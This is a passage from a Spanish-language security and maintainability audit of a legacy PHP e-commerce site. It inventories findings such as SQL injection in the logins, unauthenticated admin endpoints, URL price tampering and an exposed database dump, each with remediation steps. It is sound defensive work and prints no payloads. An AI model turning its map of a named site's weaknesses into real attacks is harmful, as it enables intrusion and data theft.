  Dreamweaver), conviviendo con `$usuario_activo`, `$desc`, `$i`, `$x`.
- Mezcla de idiomas en identificadores y en comentarios; comentarios con codificación corrupta
  (`Ã‘` por `Ñ`) por el desajuste latin1/UTF-8 (§10.4).
- Atribución y datos de contacto del autor en el pie de **decenas** de archivos
  (`index.php:594-600`, `catalogo.php:345-348`, …): ruido y dato personal innecesario en el código.

### 15.3 Documentación

| Documento | Estado | Problema |
|---|---|---|
| `README.md` | Detallado, 396 líneas | Describe una arquitectura **que no existe** (ARC-004) |
| `CHANGELOG.md` | Contiene una auditoría previa acertada | Los problemas que enumera **siguen presentes** |
| `implementation_plan.md` | 42.6 KB, plan de modernización por etapas | Sin ejecución; **servido por HTTP** |
| `implementation_plan_fase1.md` | 4.8 KB | Ídem |
| `implementation_plan_v2.md` | 685 B | Solo redirige al plan maestro |
| `Documento_Ejecutivo_Modernizacion_Fonarte_Latino.docx` | 43.9 KB, no versionado | Formato no diffeable; fuera de control de versiones |
| `pasos.txt` | 3 líneas | Instrucciones obsoletas (menciona `proyectoeventos.sql`, que no existe) |

La organización **ya había diagnosticado** el monolito, la falta de *prepared statements* y las
credenciales en claro (CHANGELOG, 2026-07-16). La deuda no es de conocimiento: es de ejecución.

### 15.4 Pruebas y automatización

| Elemento | Estado |
|---|---|
| Pruebas unitarias / de integración | **0** |
| Pruebas de humo o *checklist* de despliegue | **0** |
| Linter / formateador | **0** (no se ejecutó ninguno en el proyecto) |
| Análisis estático (PHPStan/Psalm) | **0** |
| CI (GitHub Actions u otro) | **0 workflows** |
| *Pre-commit hooks* | **0** |
| Cobertura | No aplica |
| Única verificación automatizable disponible hoy | `php -l` (T1) |

Existe un `phpunit.xml` **solo** dentro de la plantilla Laravel `Plantillas/newFonarte/` y un
`.travis.yml` dentro de `PHPMailer/`: no pertenecen a la aplicación.

### 15.5 Facilidad de cambio

| Cambio a realizar | Archivos afectados | Riesgo |
|---|---|---|
| Añadir una columna a `productos` y mostrarla | ~8 (alta, edición, 2 listados, 5 consultas de detalle) | Alto |
| Cambiar la política de escapado | 66 | Muy alto (por eso nunca se hizo) |
| Añadir un rol de administrador | 22 | Alto |
| Cambiar el color institucional | 47 puntos hardcodeados + hojas | Medio |
| Corregir un mensaje de alerta | 1 (`alertas.php`) | Bajo (**conservar este patrón**) |
| Añadir una página nueva | Copiar un archivo de 300 líneas y ajustar | Medio (propagación de defectos) |

### 15.6 Áreas que se beneficiarían de modularización gradual (sin reescritura)

1. **Capa de datos única** (`mysqli` con preparadas) → elimina 66 copias y todas las inyecciones.
2. **Capa de autorización y CSRF** (`auth.php`/`csrf.php`) → cubre las 19 páginas administrativas y los 11 endpoints funcionales de golpe.
3. **Capa de vista** (dos funciones: `render_head()` y `render_flash()`) → elimina 40 bloques
   `<head>` duplicados y desbloquea SEO.
4. **Capa de imágenes** (una función `img_url($ruta, $w)`) → resuelve PERF-001 en un solo punto.
5. **Módulo de catálogo** independiente (`productos`) y **módulo de pedidos** (`pedido`) → los dos
   únicos dominios con lógica real.

---

## 16. Dependencias y compatibilidad

### 16.1 Compatibilidad con PHP

| Versión de PHP | ¿Ejecuta el código? | Motivo |
|---|---|---|
| 5.6 | Sí (probablemente el entorno real) | Es la única versión donde `mysql_*`, etiquetas cortas y PHPMailer 5.2.16 funcionan juntos. Existe un directorio `5.6` en el repositorio (submódulo roto) |
| 7.0 – 7.4 | **No** | `mysql_free_result()` no existe ⇒ error fatal en `index.php`, `catalogo.php`, `otros.php` |
| 8.0 – 8.2 | **No** | Además de lo anterior: `__autoload()` en PHPMailer, `htmlfilter.php` con llaves, `admin_ver_producto_otro.php` con etiquetas cortas, `admin_precio_envios.php` con `mysql_real_escape_string` |
| 9.0 | **No** | `utf8_encode`/`utf8_decode` serán eliminadas |

**Conclusión de §16.1:** el código declara (README) soporte para PHP 7.4–8.1 pero **no puede
ejecutarse en ninguna versión ≥ 7**. Esto implica una de dos cosas, ambas graves:

- **(a)** el entorno de producción ejecuta PHP 5.6 o 7.0 con parches manuales no reflejados en el
  repositorio, y por tanto corre una versión **sin soporte de seguridad**; o
- **(b)** el código desplegado **diverge** del repositorio (no hay proceso de despliegue
  reproducible, OPS-001).

En ambos casos existe un riesgo de explotación por fin de soporte y una imposibilidad de
auditoría fiable del artefacto realmente servido. **Determinarlo es la primera tarea de
verificación de la Fase 0** (§22, P-01).

### 16.2 Deprecaciones y patrones obsoletos

| Elemento | Usos | Estado en PHP 8.2 | Acción |
|---|---|---|---|
| `utf8_encode` / `utf8_decode` | **238** | **Deprecado** (verificado) | Eliminar y normalizar a UTF-8 en la base |
| `get_magic_quotes_gpc()` | 66 (en código muerto) | **Eliminado** en PHP 8.0 | Eliminar el bloque `PHP_VERSION < 6` |
| `PHP_VERSION < 6` | 66 | Comparación sin sentido | Eliminar |
| `mysql_*` | 5 sitios ejecutables | **Eliminado** | Sustituir por `mysqli_free_result` |
| Etiquetas `<?` | 3 (1 archivo) | Depende de `short_open_tag` | Reemplazar por `<?php` |
| `__autoload()` | 1 (PHPMailer) | **Eliminado** en PHP 8.0 | Actualizar PHPMailer |
| Llaves para índices de cadena | 1 (PHPMailer `htmlfilter.php`) | **Eliminado** en PHP 8.0 | Archivo no usado: eliminar |
| `each()`, `create_function()`, `money_format()` | 0 | Eliminados | — |
| `ereg` / `split` | 0 | Eliminados | — |
| `mysqli_query` sin `or die` (resultado ignorado) | ~10 | Silencioso | Añadir comprobación |
| `<?=` (echo corto) | Presente (`.htaccess` y plantillas) | Siempre disponible desde 5.4 | Correcto |

### 16.3 Dependencias de terceros

| Dependencia | Versión | Ubicación | Riesgo | Acción |
|---|---|---|---|---|
| PHPMailer | 5.2.16 | `PHPMailer/` (129 archivos) | EOL, incompatible con PHP 8, CVEs de la rama 5.x | Migrar a PHPMailer 6.x vía Composer; **elimina MNT-007** |
| Zebra_Pagination | S/F (incluye `composer.json`) | `zebra_pagination/` | Bajo | Mantener; fijar versión |
| Font Awesome | 4.x | `font-awesome/` | Sin soporte | Migrar a 6.x o sustituir iconos en uso |
| Bootstrap | 3.3.6 | `css/`, `js/` | Sin soporte | Planificar actualización (ver §21) |
| jQuery | 1.11.1 (local), 1.12.0 (CDN), 1.6.4 (raíz) | `js/`, raíz, `login.php` | XSS conocido; tres versiones distintas | Unificar en 3.7.x local y eliminar las copias |
| jqBootstrapValidation | S/F | `js/`, `js/index.php` | Descontinuada | Sustituir por validación HTML5 + servidor |
| DataTables | Con jQuery 2.1.3 | `tablas_dinamicas/` | Versión antigua | Solo si se usa en administración |
| Plantillas de terceros | 9 plantillas, 2 442 archivos | `Plantillas/`, `DistribucionDigital/`, `lib/` | Ruido, licencias sin auditar, `package-lock.json` con vulnerabilidades conocidas (mencionadas en las ramas `dependabot/*` del remoto) | **Retirar del despliegue** |

### 16.4 Restricciones de actualización (por qué no basta con «actualizar PHP»)

1. Cambiar a PHP 8.2 **rompe el sitio** en `index.php`, `catalogo.php`, `otros.php`,
   `admin_ver_producto_otro.php`, `admin_precio_envios.php` y todo el envío de correo (PHP-001,
   PHP-002, PHP-003, MNT-007).
2. Actualizar PHPMailer 5→6 cambia la API (`PHPMailer\PHPMailer\PHPMailer`, excepciones obligatorias,
   `addAddress` con validación): afecta a los **14 archivos** que envían correo.
3. Actualizar jQuery 1.x→3.x rompe `$.load()` con selectores, `.size()`, `.andSelf()` y
   `$.browser` (usados en plantillas).
4. Actualizar Bootstrap 3→5 cambia el marcado de la rejilla (`.col-xs-*` eliminado), los
   `panel`/`well` y los *glyphicons* (retirados): afecta a todas las páginas.

Cada actualización es **viable pero interdependiente**: por eso el plan de §20 las ordena después
de la contención de seguridad y no las presenta como una tarea única.

---

## 17. Observabilidad, respaldos y despliegue

### 17.1 Observabilidad

| Elemento | Estado | Riesgo operativo |
|---|---|---|
| Registro de errores de aplicación | **0** `error_log()`/`syslog()` | Los fallos son invisibles para el equipo |
| Registro de accesos propio | No en el repositorio | Depende del hosting |
| Manejo de excepciones | 0 `try/catch` | Cualquier fallo interrumpe el renderizado |
| Mensajes para el usuario ante fallo | `die(mysqli_error())` | Se expone información interna y el usuario ve la página a medias |
| Monitorización / *uptime* | No hay evidencia | Un fallo del sitio (p. ej. el fatal de `mysql_free_result`) no generaría alerta |
| Trazas / *APM* | Ausente | — |
| Analítica | `analytic.php` (iframe de Power BI) + `Google Analytics` mencionado en el README pero **no implementado** | Sin datos de uso |
| Alertas de negocio | `alertas.php` es solo UI, no alertas de sistema | — |

### 17.2 Respaldos

| Elemento | Estado |
|---|---|
| Estrategia documentada | **Ninguna** (el README describe despliegue, no respaldo) |
| Script de respaldo | **Ninguno** (`bin/` solo contiene `contact_me.php`) |
| Respaldo de base de datos versionado | Sí, pero es un **dump parcial y desactualizado** (25 productos frente a 1 517 carátulas) y está **públicamente expuesto** |
| Respaldo de imágenes | No (663 MB fuera de Git por diseño, sin política de copia) |
| Procedimiento de restauración | No documentado ni probado |
| Cifrado de respaldos | No aplicable (no existen) |

**Riesgo:** el único respaldo identificable del sistema es el dump público. Si se retira por
seguridad (recomendado), el sistema quedaría **sin ningún respaldo conocido**. Por eso el plan de
§20 coloca la creación de un respaldo privado **antes** de eliminar el dump expuesto.

### 17.3 Despliegue

El `README.md:194-231` documenta un despliegue **manual por FTP/SFTP** con 7 pasos, incluidos
«editar `Connections/conexion.php` en el servidor» y «editar `rutas_absolutas.php` en el servidor».

Consecuencias verificables:

1. **Sin artefacto inmutable:** lo que se ejecuta en producción no es lo que hay en el repositorio
   (ver §16.1).
2. **Configuración divergente por construcción:** los archivos de configuración se editan
   *después* de subirlos, por lo que el repositorio nunca refleja el estado real.
3. **Sin migraciones:** los cambios de esquema se aplican «a mano» en phpMyAdmin
   (`README.md:217-219`); no hay historial, ni *rollback*, ni verificación.
4. **Sin *staging*:** no hay evidencia de entorno de pruebas separado; el `.htaccess` menciona un
   «ambiente local de pruebas (rama work)» con autenticación básica **comentada** (`.htaccess:3-8`).
5. **Sin *rollback*:** cualquier despliegue fallido se revierte volviendo a subir archivos.
6. **`5.6` es un submódulo roto** (`gitlink 160000` sin `.gitmodules`): un `git clone` no lo
   materializa y un `git submodule update` falla.

### 17.4 Tareas programadas

El `README.md:224-231` declara dos *cron jobs* (`check_streaming_links.php`,
`cleanup_carrito.php`) que **no existen** en el repositorio. No hay evidencia de ninguna tarea
programada real: ni limpieza de carritos abandonados, ni de sesiones temporales, ni de respaldos,
ni de marcado de cupones caducados.

> **Matiz verificado (para no exagerar el hallazgo):** la vigencia del cupón **sí** se comprueba
> en tiempo de uso, en `pago.php:141-146` (`if($hoy > $row_ExisteCupon['vencimiento'])`). Lo que
> falta es el proceso que marque como no disponible un cupón vencido, de modo que el sistema
> depende de que el cliente llegue al *checkout* para descubrirlo.

### 17.5 Seguridad de la plataforma (verificable en `.htaccess`)

| Control | Estado |
|---|---|
| Forzar HTTPS | **Sí** (`:37-38`) |
| `AddDefaultCharset UTF-8` | Sí (`:1`) — pero el contenido real es latin1, lo que puede forzar malinterpretación |
| Autenticación básica de entorno de pruebas | **Comentada** (`:5-8`) |
| `Strict-Transport-Security` | **No** |
| `X-Content-Type-Options` | **No** |
| `X-Frame-Options` / `frame-ancestors` | **No** ⇒ el sitio puede embeberse en un iframe (riesgo de *clickjacking* sobre el panel) |
| `Content-Security-Policy` | **No** |
| `Referrer-Policy` | **No** |
| `Permissions-Policy` | **No** |
| Compresión (`mod_deflate`) | **No** |
| Caché (`mod_expires`/`Cache-Control`) | **No** |
| Bloqueo de archivos sensibles (`.sql`, `.md`, `.txt`, `.git`) | **No** |
| Listado de directorios desactivado (`Options -Indexes`) | **No declarado** |
| Página de error 404 personalizada | **No** |

## 18. Registro de hallazgos

### 18.1 Inventario de hallazgos

**Totales: 91 hallazgos — 85 Confirmados · 4 Probables · 2 Pendientes de verificación.**
Severidad: **12 Críticos · 27 Altos · 38 Medios · 14 Bajos.** Distribución por prioridad:
**P0 = 18 · P1 = 18 · P2 = 39 · P3 = 16.**

Prioridad: **P0** = contención inmediata (24-48 h) · **P1** = 1-2 semanas · **P2** = 1-2 meses · **P3** = *backlog*.

| ID | Hallazgo | Categoría | Estado | Severidad | Prioridad |
|---|---|---|---|---|---|
| SEC-001 | Credenciales de infraestructura en `pass .txt` versionado en repositorio público | Seguridad | Confirmado | Crítica | P0 |
| SEC-002 | Credenciales de BD de producción y prueba en `conexion.php` versionado | Seguridad | Confirmado | Crítica | P0 |
| SEC-003 | Contraseña de cuenta de correo en `configuraciones_email.php` | Seguridad | Confirmado | Crítica | P0 |
| SEC-004 | Claves secretas de reCAPTCHA hardcodeadas | Seguridad | Confirmado | Alta | P0 |
| SEC-005 | Dump de base de datos con datos personales y contraseñas, descargable por HTTP | Seguridad | Confirmado | Crítica | P0 |
| SEC-006 | Inyección SQL en el inicio de sesión administrativo | Seguridad | Confirmado | Crítica | P0 |
| SEC-007 | Inyección SQL en el inicio de sesión de clientes | Seguridad | Confirmado | Crítica | P0 |
| SEC-008 | Contraseñas almacenadas en texto plano | Seguridad | Confirmado | Crítica | P0 |
| SEC-009 | Endpoints AJAX administrativos sin autenticación | Seguridad | Confirmado | Crítica | P0 |
| SEC-010 | Aprobación de pedido y envío de correo sin autenticación por GET | Seguridad | Confirmado | Crítica | P0 |
| SEC-011 | Acceso a datos de pedidos ajenos (IDOR) | Seguridad | Confirmado | Alta | P0 |
| SEC-012 | Inyección SQL por concatenación directa en capa pública y endpoints | Seguridad | Confirmado | Crítica | P0 |
| SEC-013 | Exportación completa de pedidos sin autenticación | Seguridad | Confirmado | Alta | P0 |
| SEC-014 | XSS reflejado en endpoints y en el título de búsqueda | Seguridad | Confirmado | Alta | P1 |
| SEC-015 | XSS almacenado de cliente hacia administrador | Seguridad | Confirmado | Alta | P1 |
| SEC-016 | XSS almacenado en fichas y listados públicos | Seguridad | Confirmado | Media | P1 |
| SEC-017 | Manipulación del precio del carrito desde la URL | Seguridad | Confirmado | Crítica | P0 |
| SEC-018 | Ausencia total de CSRF y operaciones de estado por GET | Seguridad | Confirmado | Alta | P1 |
| SEC-019 | Función de escapado SQL neutralizada (causa raíz) | Seguridad | Confirmado | Alta | P0 |
| SEC-020 | Carga de archivos sin autenticación ni validación de contenido | Seguridad | Confirmado | Alta | P1 |
| SEC-021 | Sesiones sin endurecer: sin HttpOnly/Secure/SameSite ni regeneración | Seguridad | Probable | Media | P2 |
| SEC-022 | Directorio `.git` dentro del *webroot* | Seguridad | Probable | Alta | P1 |
| SEC-023 | Documentación interna y datos comerciales servidos públicamente | Seguridad | Confirmado | Media | P1 |
| SEC-024 | Mensajes de error de base de datos expuestos | Seguridad | Confirmado | Media | P1 |
| SEC-025 | Dependencias front-end obsoletas con vulnerabilidades conocidas | Seguridad | Confirmado | Media | P2 |
| SEC-026 | Formularios de contacto con `mail()` y cabeceras derivadas de entrada | Seguridad | Confirmado | Baja | P3 |
| SEC-027 | Contraseña almacenada en la sesión del cliente | Seguridad | Confirmado | Baja | P3 |
| ARC-001 | Monolito sin capas: lógica, datos y presentación en el mismo archivo | Arquitectura | Confirmado | Alta | P2 |
| ARC-002 | Duplicación estructural (66 y 22 copias de funciones clave) | Arquitectura | Confirmado | Alta | P2 |
| ARC-003 | Configuración por edición de archivos comentados | Arquitectura | Confirmado | Media | P1 |
| ARC-004 | Documentación (`README`) describe una arquitectura inexistente | Arquitectura | Confirmado | Media | P2 |
| ARC-005 | Dos modelos de producto en paralelo (`productos` / `productos_otros`) | Arquitectura | Confirmado | Media | P3 |
| ARC-006 | Navegación y flujos resueltos con redirección de JavaScript | Arquitectura | Confirmado | Media | P2 |
| PHP-001 | Llamadas a `mysql_free_result()` ejecutables impiden ejecutar en PHP ≥ 7 | PHP | Confirmado | Crítica | P0 |
| PHP-002 | Etiquetas cortas `<?` provocan error de sintaxis con la configuración recomendada | PHP | Confirmado | Alta | P0 |
| PHP-003 | `GetSQLValueString` duplicada y sin escapado real | PHP | Confirmado | Alta | P0 |
| PHP-004 | `utf8_encode`/`utf8_decode` deprecadas y usadas en cadena | PHP | Confirmado | Media | P1 |
| PHP-005 | Código muerto de compatibilidad (`PHP_VERSION < 6`, `get_magic_quotes_gpc`) | PHP | Confirmado | Baja | P3 |
| PHP-006 | Bucles `do/while` sobre resultados vacíos y accesos sin `isset` | PHP | Confirmado | Baja | P2 |
| PHP-007 | Variables globales y dependencias implícitas entre archivos | PHP | Confirmado | Media | P2 |
| JS-001 | Tres versiones de jQuery, dos cargadas en la misma página | JavaScript/AJAX | Confirmado | Media | P2 |
| JS-002 | Búsqueda incremental sin *debounce* ni manejo de errores | JavaScript/AJAX | Confirmado | Media | P2 |
| JS-003 | Endpoints que mezclan SQL, lógica y HTML en la respuesta | JavaScript/AJAX | Confirmado | Alta | P1 |
| JS-004 | Parámetros no codificados en las peticiones `.load()` | JavaScript/AJAX | Confirmado | Media | P2 |
| JS-005 | Inserción de HTML del servidor con `innerHTML` y `document.write` | JavaScript/AJAX | Confirmado | Alta | P1 |
| JS-006 | Validación solo en cliente y archivos JS inválidos | JavaScript/AJAX | Confirmado | Media | P2 |
| DB-001 | Ausencia total de claves foráneas y de restricciones `UNIQUE` | Base de datos | Confirmado | Alta | P2 |
| DB-002 | Solo clave primaria: cero índices secundarios | Base de datos | Confirmado | Alta | P2 |
| DB-003 | Identificadores foráneos y precios con tipos inadecuados | Base de datos | Confirmado | Alta | P2 |
| DB-004 | Charset mixto `latin1`/`utf8mb3` | Base de datos | Confirmado | Media | P2 |
| DB-005 | Consultas ineficientes: `SELECT *`, `RAND()`, `LIKE '%…%'` | Base de datos | Confirmado | Media | P2 |
| DB-006 | Cero sentencias preparadas y cero transacciones | Base de datos | Confirmado | Alta | P1 |
| DB-007 | Dump desactualizado usado como única referencia de esquema | Base de datos | Confirmado | Media | P2 |
| PERF-001 | Imágenes sin optimizar: 663 MB, media 408 KB, servidas a tamaño completo | Rendimiento | Confirmado | Alta | P2 |
| PERF-002 | Sin carga diferida, sin `srcset` y sin WebP | Rendimiento | Confirmado | Media | P2 |
| PERF-003 | `ORDER BY RAND()` en cuatro consultas del inicio | Rendimiento | Confirmado | Media | P2 |
| PERF-004 | Consultas del inicio sin `LIMIT` | Rendimiento | Confirmado | Media | P2 |
| PERF-005 | Conteo de paginación con `SELECT *` y `mysqli_num_rows` | Rendimiento | Confirmado | Media | P2 |
| PERF-006 | CSS crítico generado en línea en cada petición | Rendimiento | Confirmado | Baja | P3 |
| PERF-007 | Sin compresión ni cabeceras de caché HTTP | Rendimiento | Probable | Media | P2 |
| PERF-008 | Recursos duplicados y dependencias externas bloqueantes | Rendimiento | Confirmado | Baja | P3 |
| CSS-001 | Hojas de estilo sin uso (`style.css`, `tarjeta.css`, `estilo.css`) | CSS | Confirmado | Baja | P3 |
| CSS-002 | 546 estilos en línea en el código PHP | CSS | Confirmado | Media | P3 |
| CSS-003 | Uso abusivo de `!important` e inline | CSS | Confirmado | Baja | P3 |
| CSS-004 | CSS inválido en el generador `estilos.php` | CSS | Confirmado | Baja | P3 |
| CSS-005 | Sin sistema de diseño: 47 repeticiones del color institucional | CSS | Confirmado | Media | P3 |
| ACC-001 | Ausencia de `<h1>` y jerarquía de encabezados rota | Accesibilidad | Confirmado | Media | P2 |
| ACC-002 | `lang="en"` en un sitio en español | Accesibilidad | Confirmado | Baja | P3 |
| ACC-003 | Imágenes sin texto alternativo (29 de 34) | Accesibilidad | Confirmado | Media | P2 |
| ACC-004 | Etiquetas de formulario sin asociación real | Accesibilidad | Confirmado | Media | P2 |
| ACC-005 | Actualizaciones dinámicas sin `aria-live` ni gestión de foco | Accesibilidad | Confirmado | Media | P2 |
| ACC-006 | Foco visible y contraste no verificados | Accesibilidad | Pendiente | Media | P3 |
| SEO-001 | Sin `robots.txt` ni `sitemap.xml` | SEO | Confirmado | Media | P2 |
| SEO-002 | Sin canónicas, Open Graph ni datos estructurados | SEO | Confirmado | Media | P2 |
| SEO-003 | Metadescripciones vacías en todas las páginas de contenido | SEO | Confirmado | Media | P2 |
| SEO-004 | *Slug* ignorado por la reescritura: variantes infinitas de la misma ficha | SEO | Confirmado | Alta | P2 |
| SEO-005 | Tratamiento del error 404 no verificado | SEO | Pendiente | Media | P2 |
| SEO-006 | Títulos genéricos y duplicados | SEO | Confirmado | Baja | P3 |
| SEO-007 | Favicon por HTTP absoluto y archivos de 0 bytes | SEO | Confirmado | Media | P2 |
| MNT-001 | 119 archivos PHP en la raíz sin organización modular | Mantenibilidad | Confirmado | Alta | P1 |
| MNT-002 | Duplicación masiva de código y metadatos | Mantenibilidad | Confirmado | Alta | P2 |
| MNT-003 | Sin pruebas, sin CI, sin análisis estático ni formateadores | Mantenibilidad | Confirmado | Media | P2 |
| MNT-004 | Archivos de respaldo, prueba y andamiaje en producción | Mantenibilidad | Confirmado | Baja | P1 |
| MNT-005 | Código muerto y comentado extenso | Mantenibilidad | Confirmado | Baja | P3 |
| MNT-006 | Documentación contradictoria y desactualizada | Mantenibilidad | Confirmado | Media | P2 |
| OPS-001 | Despliegue manual por FTP sin artefacto ni migraciones | Operación | Confirmado | Alta | P1 |
| OPS-002 | `.htaccess` sin cabeceras de seguridad | Operación | Probable | Media | P2 |
| OPS-003 | Repositorio Git dentro del *webroot* | Operación | Confirmado | Alta | P1 |
| OPS-004 | Sin observabilidad ni registro de errores | Operación | Confirmado | Alta | P2 |
| OPS-005 | Sin estrategia de respaldo ni de restauración | Operación | Confirmado | Alta | P1 |
| OPS-006 | Tareas programadas declaradas que no existen | Operación | Confirmado | Baja | P3 |

### 18.2 Registro detallado — Arquitectura

#### ARC-001 — Monolito sin capas
- **Categoría:** Arquitectura · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** 119 archivos PHP de la raíz; representativo `producto_detalle.php` (584 líneas).
- **Evidencia:** en un mismo archivo conviven la consulta (`:120-188`), la lógica del carrito (`:194-226`), el `<head>` con metadatos (`:232-270`), el HTML (`:270-560`), CSS y JS en línea, y el cierre de resultados. No existe capa de datos: 5 copias del bloque `SELECT` de `productos` en `index.php:36-65,74-103,111-140,148-177` y `catalogo.php:64-90`.
- **Análisis:** no es un defecto por no usar MVC; es un defecto porque **no existe ningún punto único** donde aplicar validación, autorización o escapado, lo que ya produjo los hallazgos SEC-009 (endpoints sin guarda) y SEC-019 (escapado neutralizado).
- **Impacto:** cualquier corrección transversal exige editar decenas de archivos; alto riesgo de regresión en cada cambio.
- **Recomendación:** introducir de forma incremental cuatro archivos compartidos: `lib/db.php` (preparadas), `lib/auth.php` (sesión + CSRF), `lib/view.php` (`head`, metadatos, flash) y `lib/img.php` (URL de imagen). No es necesario tocar la estructura de carpetas ni introducir un *framework*.
- **Verificación:** que los 11 endpoints funcionales y las 19 páginas administrativas incluyan `auth.php`; prueba de regresión funcional por módulo (§22, P-08).

#### ARC-002 — Duplicación estructural
- **Categoría:** Arquitectura · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** `GetSQLValueString`: 66 definiciones (p. ej. `index.php:3-32`, `login.php:8-37`); `isAuthorized`: 22 definiciones (p. ej. `admin_home.php:9-33`); bloques `<head>`: ~40 archivos; PHPMailer: 14 archivos con la misma configuración SMTP repetida.
- **Evidencia:** conteo por patrón `function GetSQLValueString` / `function isAuthorized`.
- **Análisis:** la duplicación es el **mecanismo** por el cual un defecto se propaga: el escapado fue comentado en 60 archivos distintos; la guarda de sesión se omitió en 9 endpoints porque no había una función que la impusiera.
- **Impacto:** el mantenimiento se vuelve cuadrático respecto al número de páginas.
- **Recomendación:** centralizar y eliminar las copias; prohibir nuevas copias mediante revisión de código.
- **Verificación:** `grep -c "function GetSQLValueString"` debe ser 1.

#### ARC-003 — Configuración por edición de archivos comentados
- **Categoría:** Arquitectura · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P1
- **Ubicación:** `Connections/conexion.php:1-42`; `rutas_absolutas.php:1-21`.
- **Evidencia:** tres bloques (local, prueba, producción) que se activan comentando y descomentando; `$ruta_absoluta` con dos valores alternativos comentados.
- **Análisis:** el entorno no es una variable del despliegue sino un **estado del archivo fuente**. Esto hace imposible versionar una configuración válida y garantiza la deriva entre repositorio y servidor (§16.1). Es también la causa de que las credenciales de producción estén en el repositorio (SEC-002).
- **Impacto:** riesgo de subir credenciales locales a producción o de desplegar con la URL base equivocada (rompe todas las rutas absolutas).
- **Recomendación:** leer de variables de entorno con valores por defecto explícitos y un archivo de configuración **fuera del *document root***; documentar las variables en `.env.example`.
- **Verificación:** el repositorio no contiene credenciales; el despliegue depende solo de variables del servidor.

#### ARC-004 — Documentación que describe una arquitectura inexistente
- **Categoría:** Arquitectura · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `README.md:71-120` (estructura), `:134` («Prepared Statements»), `:343-349` (convenciones), `:358-376` (seguridad).
- **Evidencia:** la tabla de §5.2 de este dictamen: `includes/` vacía, `api/` inexistente, `sitemap_generator.php`/`robots.txt`/`bin/check_streaming_links.php`/`admin_pedidos_dashboard.php`/`js/cart.js` inexistentes; «PHP 7.4–8.1» incompatible; «Prepared Statements» = 0; «CSRF en cada formulario» = 0.
- **Análisis:** el documento mezcla estado presente y objetivo sin distinción. Cualquier tercero (o el propio equipo) que planifique a partir de él parte de supuestos falsos.
- **Impacto:** decisiones de arquitectura y estimaciones basadas en datos incorrectos.
- **Recomendación:** separar `README.md` (estado real) de `ROADMAP.md` (objetivo); marcar explícitamente lo no implementado con `[PENDIENTE]`.
- **Verificación:** cada elemento listado en el README debe existir o estar marcado como pendiente.

#### ARC-005 — Dos modelos de producto en paralelo
- **Categoría:** Arquitectura · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P3
- **Ubicación:** tablas `productos` y `productos_otros` (+ `cat_otros`, `cat_tallas`); páginas duplicadas `producto_detalle.php`/`producto_detalle_otro.php`, `admin_productos.php`/`admin_productos_otros.php`, `admin_ver_producto.php`/`admin_ver_producto_otro.php`, `otros.php`/`otros_.php`.
- **Evidencia:** `CREATE TABLE productos_otros` replica 24 columnas de `productos`; el flujo de carrito tiene dos rutas (`producto_detalle.php:205` y `producto_detalle_otro.php:172`) con lógica casi idéntica.
- **Análisis:** la duplicación funcional duplica también los defectos: SEC-017 existe en ambas rutas.
- **Impacto:** cada corrección debe hacerse dos veces; el catálogo "otros" queda sistemáticamente menos auditado.
- **Recomendación:** unificar con una tabla `producto_variantes` (`id_producto`, `tipo`, `talla`, `precio`) manteniendo `productos` como entidad única.
- **Verificación:** una sola ruta de alta y una sola de detalle.

#### ARC-006 — Flujos resueltos con redirección de JavaScript
- **Categoría:** Arquitectura · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** 87 usos de `window.location` inyectado en HTML; ejemplos `ajax_contenido_borra_prod.php:56`, `login.php:79,82`, `procesa.php:81`, `d_semana.php:72`, `catalogo`/`producto_detalle.php:221`.
- **Evidencia:** el servidor responde `200 OK` con `<script>window.location="…"</script>` en lugar de emitir un `302`.
- **Análisis:** rompe el modelo HTTP: los *bots*, el botón "atrás", los clientes sin JavaScript y las herramientas de prueba no ven la redirección. Impide además implementar PRG (*Post/Redirect/Get*), lo que provoca reenvíos de formulario al recargar y duplicación de pedidos.
- **Impacto:** experiencia inconsistente, riesgo de doble envío en el alta de pedidos y de comentarios.
- **Recomendación:** sustituir por `header('Location: …', true, 303); exit;` y reservar JavaScript para UI.
- **Verificación:** las operaciones de escritura responden con `3xx` y no con HTML.

### 18.3 Registro detallado — PHP

#### PHP-001 — `mysql_free_result()` impide ejecutar en PHP ≥ 7
- **Categoría:** PHP · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `index.php:606`; `catalogo.php:355`; `otros.php:249` y `:251`.
- **Evidencia:** llamada incondicional al final del archivo: `<?php mysql_free_result($lanzamientos); ?>`. Prueba T3: `function_exists('mysql_free_result')` devuelve **NO** en PHP 8.2. Las demás apariciones del árbol están comentadas (`js_despliega_art.php:257`).
- **Análisis:** la función fue **eliminada** en PHP 7.0. Al ejecutarse al final del archivo, el HTML ya se ha emitido: el usuario recibe la página pero la petición termina en `Fatal error`, se rompe el `output buffering` y cualquier `log_errors` acumula ruido. En `otros.php` hay dos llamadas, la segunda nunca se alcanza.
- **Impacto:** determina que **el sitio no pueda operar en PHP ≥ 7**, lo que a su vez implica que producción corre una versión sin soporte o que el código desplegado difiere del repositorio.
- **Recomendación:** eliminar las cuatro llamadas (no son necesarias: `mysqli` libera al finalizar la petición) o sustituirlas por `mysqli_free_result()`. Es un cambio de una línea por archivo.
- **Verificación:** `php -l` + ejecución de la página con `display_errors=On` y `error_reporting=E_ALL` sin mensajes; `grep -n "mysql_free_result" *.php` sin resultados ejecutables.

#### PHP-002 — Etiquetas cortas provocan error de sintaxis
- **Categoría:** PHP · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P0
- **Ubicación:** `admin_ver_producto_otro.php:354`, `:357`, `:360`.
- **Evidencia:** `<?php if($row_Otros['s']==1){ ?>checked<?  } ?>`. Prueba T1: `Parse error: Unclosed '{' on line 357 … on line 504`. Prueba T2: con `-d short_open_tag=1` el archivo **no** presenta errores.
- **Análisis:** `short_open_tag` está en `Off` por omisión desde PHP 5.4 y así se recomienda en producción. El `<?` de cierre no se interpreta, la llave de cierre se pierde y el archivo entero deja de compilar. Es el **único** archivo del árbol con este problema, lo que indica que es un resto de edición manual.
- **Impacto:** la página de edición de productos alternativos devuelve un error de servidor: **el módulo "otros" es inoperable en cualquier PHP moderno**.
- **Recomendación:** reemplazar las tres etiquetas por `<?php … ?>`.
- **Verificación:** `php -l admin_ver_producto_otro.php` sin errores con la configuración por omisión.

